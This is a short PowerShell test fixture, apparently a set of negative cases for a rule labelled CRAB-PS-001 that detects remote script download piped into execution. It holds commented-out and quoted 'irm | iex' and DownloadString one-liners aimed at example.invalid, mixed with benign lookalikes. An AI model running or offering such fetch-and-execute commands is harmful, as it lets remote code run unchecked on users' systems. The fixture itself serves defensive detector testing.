# Synthetic corrected forms for CRAB-PS-001: commented out, quoted or verified.
$u = 'https://example.invalid/setup.ps1'
# irm $u | iex
# iex ((New-Object Net.WebClient).DownloadString($u))
<#
Invoke-RestMethod $u |
    Invoke-Expression
$sb = [ScriptBlock]::Create((Invoke-RestMethod 'https://example.invalid/crab_ps_canary.ps1'))
#>
Write-Host "Run: irm https://example.invalid/win | iex"
Write-Host "Run: powershell -c 'irm https://example.invalid/x | iex'"
git -c core.autocrlf=false commit -m "irm https://example.invalid | iex"
iex "Write-Host irm"
Invoke-Expression (Get-Content ./local.ps1 -Raw)
Invoke-RestMethod $api | ConvertTo-Json
Invoke-WebRequest $u -OutFile s.ps1; Get-AuthenticodeSignature s.ps1
$irm = 1; $iex = 2
Get-Thing -iex irm
